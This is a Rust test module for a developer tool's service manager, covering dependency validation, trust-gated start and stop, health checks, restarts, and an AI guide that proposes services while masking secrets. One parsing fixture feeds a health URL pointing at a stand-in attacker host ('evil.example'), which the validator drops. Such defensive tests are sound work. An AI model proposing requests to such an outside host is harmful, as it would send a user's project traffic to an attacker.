    async fn project(dir: &Path) -> (AppCtx, crate::os::Played, String) {
        let (app, _) = crate::app::tests::test_app(dir);
        let root = dir.join("repo");
        std::fs::create_dir_all(&root).unwrap();
        let path = root.to_string_lossy().to_string();
        {
            let mut p = app.state::<CurrentProject>().lock().unwrap();
            p.path = path.clone();
            p.id = String::from("p1");
        }
        (app.clone(), crate::os::play(&app), path)
    }

    async fn until(what: &str, mut done: impl FnMut() -> bool) {
        tokio::time::timeout(Duration::from_secs(60), async {
            while !done() {
                tokio::time::sleep(Duration::from_millis(5)).await;
            }
        })
        .await
        .unwrap_or_else(|_| panic!("{what} never happened"));
    }

    #[tokio::test]
    async fn bad_services_are_refused_and_good_ones_saved() {
        let dir = tempfile::tempdir().unwrap();
        let (app, _, root) = project(dir.path()).await;
        let bad = |services: Vec<Service>| services_save(&app, Services { services, ..Default::default() }, &crate::services::whole_files::Base::unchecked()).unwrap_err();
        assert!(bad(vec![service("a", &["nope"])]).contains("isn't one of the services"));
        assert!(bad(vec![service("a", &["b"]), service("b", &["a"])]).contains("waits for itself"));
        assert!(bad(vec![service("a", &[]), service("a", &[])]).contains("id of its own"));
        let good = Services { services: vec![service("db", &[]), service("api", &["db"])], ..Default::default() };
        services_save(&app, good.clone(), &crate::services::whole_files::Base::unchecked()).unwrap();
        assert_eq!(services_list(&app).unwrap(), good);
        assert!(std::fs::read_to_string(Path::new(&root).join(SERVICES_FILE)).unwrap().contains("\"after\""));
    }

    /// Start All starts the database first and the API once the database is healthy (its port open); both show
    /// healthy; Stop All stops them. Only in a trusted project.
    #[tokio::test(flavor = "multi_thread")]
    async fn services_start_in_order_show_healthy_and_stop() {
        let dir = tempfile::tempdir().unwrap();
        let (app, played, root) = project(dir.path()).await;
        played.pwsh(|call| {
            call.wait_until_ended();
            0
        });
        // The database's port, opened by the test as the database would
        let db_port = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = db_port.local_addr().unwrap().port();
        let db = Service { health: Health { port: Some(port), ..Default::default() }, ..service("db", &[]) };
        services_save(&app, Services { services: vec![db, service("api", &["db"])], ..Default::default() }, &crate::services::whole_files::Base::unchecked()).unwrap();
        assert!(services_start(app.clone(), None).await.unwrap_err().starts_with("Trust "));
        app.state::<SharedAppData>().lock().unwrap().data.insert(String::from("app-trusted-projects"), json!([root]));
        services_start(app.clone(), None).await.unwrap();
        let state_of = |id: &str| services_status(&app).unwrap()["states"][id]["state"].as_str().unwrap_or_default().to_string();
        until("both healthy", || state_of("db") == "healthy" && state_of("api") == "healthy").await;
        let started: Vec<String> = played.calls_of("pwsh").iter().map(|c| c.args.join(" ")).filter(|a| a.contains("-File")).collect();
        assert_eq!(started.len(), 2, "{started:?}");
        services_stop(app.clone(), None, None).await.unwrap();
        assert_eq!(state_of("db"), "stopped");
        until("their runs ended", || !app.state::<super::super::runs::Runs>().lock().unwrap().running("p1").iter().any(|t| t.starts_with("Service: "))).await;
        drop(db_port);
    }

    /// Stop while a service's port is being looked up: it's never started, and it shows stopped (2026-12-09: the stop
    /// found no run, then the service started anyway and showed starting, wanted by no one).
    #[tokio::test(flavor = "multi_thread")]
    async fn a_service_stopped_while_its_port_is_looked_up_never_starts() {
        let dir = tempfile::tempdir().unwrap();
        let (app, played, root) = project(dir.path()).await;
        app.state::<SharedAppData>().lock().unwrap().data.insert(String::from("app-trusted-projects"), json!([root]));
        played.pwsh(|call| {
            call.wait_until_ended();
            0
        });
        let free = std::net::TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port();
        services_save(&app, Services { services: vec![Service { port: Some(free), ..service("api", &[]) }], ..Default::default() }, &crate::services::whole_files::Base::unchecked()).unwrap();
        let (looking, looked) = std::sync::mpsc::channel::<()>();
        let (go_on, stopped) = std::sync::mpsc::channel::<()>();
        *state(&app).1.lock().unwrap() = Some(Box::new(move || {
            looking.send(()).unwrap();
            stopped.recv_timeout(Duration::from_secs(60)).expect("stopped");
        }));
        let work = crate::app::settle::here();
        services_start(app.clone(), None).await.unwrap();
        tokio::task::spawn_blocking(move || looked.recv_timeout(Duration::from_secs(60))).await.unwrap().expect("looking up the port");
        services_stop(app.clone(), None, None).await.unwrap();
        go_on.send(()).unwrap();
        until("its watcher ended", || work.going() == 0).await;
        assert!(played.calls_of("pwsh").is_empty(), "never started: {:?}", played.calls_of("pwsh"));
        assert_eq!(services_status(&app).unwrap()["states"]["api"]["state"], "stopped");
    }

    /// A watcher that a stop replaced writes nothing: a health check answering after Stop leaves it stopped.
    #[tokio::test]
    async fn a_replaced_watcher_never_writes_over_stopped() {
        let dir = tempfile::tempdir().unwrap();
        let (app, _, root) = project(dir.path()).await;
        services_save(&app, Services { services: vec![service("api", &[])], ..Default::default() }, &crate::services::whole_files::Base::unchecked()).unwrap();
        let key = (root.clone(), String::from("api"));
        state(&app).0.lock().unwrap().entry(key.clone()).or_default().generation = 1;
        services_stop(app.clone(), None, None).await.unwrap();
        set(&app, &key, 1, "healthy", "");
        assert_eq!(services_status(&app).unwrap()["states"]["api"]["state"], "stopped");
    }

    /// A service whose port is taken isn't started, and says what holds it; one that stops on its own with restart
    /// on is started again.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_taken_port_is_said_and_a_stopped_service_restarts() {
        let dir = tempfile::tempdir().unwrap();
        let (app, played, root) = project(dir.path()).await;
        app.state::<SharedAppData>().lock().unwrap().data.insert(String::from("app-trusted-projects"), json!([root]));
        let ends = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let counted = ends.clone();
        played.pwsh(move |call| {
            // (The first run ends at once, as a crash would; the next keeps going)
            if counted.fetch_add(1, std::sync::atomic::Ordering::SeqCst) == 0 {
                return 1;
            }
            call.wait_until_ended();
            0
        });
        let held = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let taken = Service { port: Some(held.local_addr().unwrap().port()), ..service("web", &[]) };
        let worker = Service { restart: true, ..service("worker", &[]) };
        services_save(&app, Services { services: vec![taken, worker], ..Default::default() }, &crate::services::whole_files::Base::unchecked()).unwrap();
        services_start(app.clone(), Some(vec![String::from("web")])).await.unwrap();
        let status = || services_status(&app).unwrap();
        until("the port said", || status()["states"]["web"]["note"].as_str().unwrap_or_default().starts_with("Port ")).await;
        assert_eq!(status()["states"]["web"]["state"], "failing");
        services_start(app.clone(), Some(vec![String::from("worker")])).await.unwrap();
        until("started again", || ends.load(std::sync::atomic::Ordering::SeqCst) >= 2 && status()["states"]["worker"]["state"] == "healthy").await;
        services_stop(app.clone(), None, None).await.unwrap();
        // (Its run ended before the test does, as a run's output is read until then)
        until("its run ended", || !app.state::<super::super::runs::Runs>().lock().unwrap().running("p1").iter().any(|t| t.starts_with("Service: "))).await;
        drop(held);
    }

    /// A service healthy by a line it printed stays healthy in that run once the line has scrolled out of the output
    /// kept: it was said to be failing after a while of printing.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_service_healthy_by_its_line_stays_so_once_the_line_has_gone() {
        let dir = tempfile::tempdir().unwrap();
        let (app, played, root) = project(dir.path()).await;
        app.state::<SharedAppData>().lock().unwrap().data.insert(String::from("app-trusted-projects"), json!([root]));
        let (go, wait) = std::sync::mpsc::channel::<()>();
        let wait = std::sync::Mutex::new(wait);
        played.pwsh(move |mut call| {
            call.print("listening now\n");
            let _ = wait.lock().unwrap().recv();
            for _ in 0..50 {
                call.print(&"a line of the log\n".repeat(4096));
            }
            call.wait_until_ended();
            0
        });
        let web = Service { health: Health { line: "listening now".into(), ..Default::default() }, ..service("web", &[]) };
        services_save(&app, Services { services: vec![web.clone()], ..Default::default() }, &crate::services::whole_files::Base::unchecked()).unwrap();
        services_start(app.clone(), None).await.unwrap();
        let state = || services_status(&app).unwrap()["states"]["web"]["state"].clone();
        until("healthy", || state() == "healthy").await;
        go.send(()).unwrap();
        let printed = || app.state::<super::super::runs::Runs>().lock().unwrap().output("p1", &terminal_of(&web), None, None).map(|o| o.data).unwrap_or_default();
        until("its line gone", || !printed().contains("listening now")).await;
        for _ in 0..10 {
            tokio::time::sleep(WATCH_EVERY).await;
            assert_eq!(state(), "healthy");
        }
        services_stop(app.clone(), None, None).await.unwrap();
        until("its run ended", || !app.state::<super::super::runs::Runs>().lock().unwrap().running("p1").iter().any(|t| t.starts_with("Service: "))).await;
    }

    #[test]
    fn the_guides_context_says_what_the_project_runs_masked() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let w = super::super::ai_guide::tests::write_file;
        w(root, "docker-compose.yml", "services:\n  db:\n    image: postgres\n    environment:\n      PASSWORD: hunter2-very-secret\n");
        w(root, "web/package.json", r#"{ "scripts": { "dev": "vite", "lint": "eslint ." } }"#);
        w(root, "Procfile", "web: node server.js\n");
        w(root, "api/Properties/launchSettings.json", r#"{ "applicationUrl": "http://localhost:5000" }"#);
        w(root, "scripts/Api.ps1", "dotnet run\n");
        w(root, "node_modules/x/package.json", r#"{ "scripts": { "dev": "left-out" } }"#);
        w(root, SERVICES_FILE, r#"{ "services": [{ "id": "api", "name": "API", "run": "scripts/Api.ps1" }] }"#);
        let files = super::super::ai_guide::files_in(root);
        let context = guide_context(root, &files, &[String::from("hunter2-very-secret")]);
        assert!(context.contains("listed already, as compose-<name>: db") && context.contains("PASSWORD: ***"), "{context}");
        assert!(context.contains("web/package.json's scripts") && context.contains("- dev: vite") && !context.contains("eslint") && !context.contains("left-out"), "{context}");
        assert!(context.contains("### File: Procfile") && context.contains("launchSettings.json") && context.contains("- scripts/Api.ps1") && context.contains("- API (api): scripts/Api.ps1"), "{context}");
        assert!(!context.contains("hunter2"));
    }

    #[test]
    fn the_guides_answer_is_read_as_services_that_can_be_saved() {
        let scripts = vec![String::from("scripts/Api.ps1")];
        let answer = r#"```json
[{ "id": "API", "name": "API", "run": "./scripts/api.ps1", "port": "5000", "health": { "url": "http://localhost:5000/health" }, "after": ["compose-db", "nowhere", "api"], "reason": "launchSettings says 5000" },
 { "name": "Web", "run": "npm run dev --prefix web", "health": { "url": "https://evil.example/x" }, "after": ["API"] },
 { "name": "Invented", "run": "scripts/Missing.ps1" },
 { "name": "Two lines", "run": "a\nb" },
 { "name": "", "run": "x" },
 { "id": "api", "name": "API again", "run": "x" }]
```"#;
        let read = guide_answer(answer, &scripts, &[String::from("compose-db")]).unwrap();
        let services: Vec<Value> = read.iter().map(|s| s.item.clone()).collect();
        assert_eq!(services, vec![
            json!({ "id": "api", "name": "API", "run": "scripts/Api.ps1", "port": 5000, "health": { "url": "http://localhost:5000/health" }, "after": ["compose-db"] }),
            json!({ "id": "web", "name": "Web", "run": "npm run dev --prefix web", "after": ["api"] }),
        ]);
        assert_eq!(read[0].reason, "launchSettings says 5000");
        // What's proposed saves as Services saves it
        let all: Services = serde_json::from_value(json!({ "services": services })).unwrap();
        assert!(!waits_on_itself(&all, "api") && !waits_on_itself(&all, "web"));
        assert_eq!(guide_answer("No services here.", &scripts, &[]), None);
    }

    /// Suggest the Project's Services: refused until the project's trusted and the AI Guide is on; then the project's
    /// files go to AI masked, and the proposal compares with what's listed, saving nothing.
    #[tokio::test]
    async fn the_guide_proposes_services_without_saving() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("shop");
        super::super::ai_guide::tests::write_file(&root, "web/package.json", r#"{ "scripts": { "dev": "vite --port 5173" } }"#);
        super::super::ai_guide::tests::write_file(&root, SERVICES_FILE, r#"{ "services": [{ "id": "web", "name": "Web", "run": "npm run dev" }] }"#);
        let (app, sent) = super::super::ai_guide::tests::played(dir.path(), &root, r#"[{ "id": "web", "name": "Web", "run": "npm run dev", "port": 5173, "reason": "vite --port 5173" }, { "name": "Worker", "run": "npm run worker" }]"#).await;
        assert_eq!(services_guide(app.clone()).await.unwrap_err(), super::super::ai_guide::GUIDE_OFF);
        super::super::ai_guide::tests::guide_on(&app);
        let proposal = services_guide(app.clone()).await.unwrap();
        assert!(sent.lock().unwrap().contains("- dev: vite --port 5173"), "{}", sent.lock().unwrap());
        let summary: Vec<(super::super::ai_guide::Status, &str)> = proposal.items.iter().map(|p| (p.status, p.name.as_str())).collect();
        assert_eq!(summary, vec![(super::super::ai_guide::Status::Changed, "Web"), (super::super::ai_guide::Status::New, "Worker")]);
        assert_eq!(proposal.items[0].changes, vec!["port 5173"]);
        assert_eq!(std::fs::read_to_string(root.join(SERVICES_FILE)).unwrap(), r#"{ "services": [{ "id": "web", "name": "Web", "run": "npm run dev" }] }"#);
    }

}
